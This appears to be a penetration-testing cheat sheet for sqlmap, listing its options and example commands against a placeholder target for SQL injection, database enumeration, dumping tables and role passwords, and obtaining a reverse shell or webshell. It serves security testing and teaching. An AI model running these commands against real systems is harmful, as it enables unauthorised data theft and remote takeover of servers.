--8<-- "components/legal-disclaimers.md:active"

SQLi finder and exploit tool.

```bash
sqlmap -u http://target [OPTIONS]
```

!!! tip "Cache"
	SQLMap stores its cache in `~/.local/share/sqlmap/output`. You can remove this folder to get back to a fresh start.

## Top Options

> Initial access

- `-u [t]` : Set target URL.

- `--batch` : Does not prompt the user in the terminal.
- `--cookie=[c]` : Cookie to add to the request.
- `--data=[d]` : Data to send.
- `--dbms=[d]` : DBMS to choose.
- `--level={1,5}` : Level of the request. Default 1.
- `-p [p]` : Parameter to test.
- `-r [f]` : Reads request from file.
- `--random-agent` : Randomizes the user agent in the generated HTTP request.
- `--risk={1,3}` : Risk level. High levels can feature dangerous operations.
- `--technique=[t]` : Technique tu use (see types of injections), `--technique=U` would be union-based only.

***

> Content listing

- `-a` : Lists all.
- `-b` : Lists DBMS banner.
- `-C [c]` : Column to enumerate.
- `--columns` : Lists columns.
- `--current-user` : Outputs current db role.
- `--current-db` : Outputs current db.
- `-D [d]` : DB to enumerate.
- `--dbs` : Lists DBs.
- `--dump` : Dump DBMS table entries.
- `--dump-all` : Dump everything.
- `--passwords` : DBMS roles passwords.
- `-T [t]` : Table to enumerate.
- `--tables` : Lists tables.

***

> Extra RCE

- `--os-pwn` : Gives a reverse shell.
- `--os-shell` : Gives a webshell.

## Injecting in a variable

> **Goal** : Inject in a variable.

```bash
# Simple injection.
sqlmap -u http://target --data="user=test&password=test"

# With session cookie.
sqlmap -u http://target --data="user=test&password=test" --cookie="PHPSESSID=..."

# Reads the HTTP request from a file.
sqlmap -r req

# Only tries to inject in p1.
sqlmap -u "http://target?p1=1&p2=2" -p p1
```

## Listing content

> **Goal** : List the content of the db.

```bash
# All dbs.
sqlmap -u http://target --data ... --cookie ... --dbs

# All tables in mydb.
sqlmap -u http://target ... -D mydb --tables

# Columns in mytable (in mydb).
slqmap -u http://target ... -D mydb -T mytable --columns

# Dump.
sqlmap -u http://target ... -D mydb --dump
```

## Getting DB metadata

> **Goal** : Know the dbms, the db and the current user.

```bash
# DBMS.
sqlmap -u http://target --data ... --cookie ... -b

# DB.
sqlmap -u http://target ... --current-db

# Current role.
sqlmap -u http://target ... --current-user
```

## Injection types

| Type             | Symbol | Description                                                              |
| ---------------- | ------ | ------------------------------------------------------------------------ |
| Union-based      | U      | Uses unions in the injected request to collect more information.         |
| Error-based      | E      | Provokes an error in the request to output an error containing the data. |
| Stacked          | S      | Stack a query next to the original one.                                  |
| Boolean-based    | B      | Uses boolean conditions. Slow.                                           |
| Time-based blind | T      | Uses time to express a boolean. Really slow.                             |
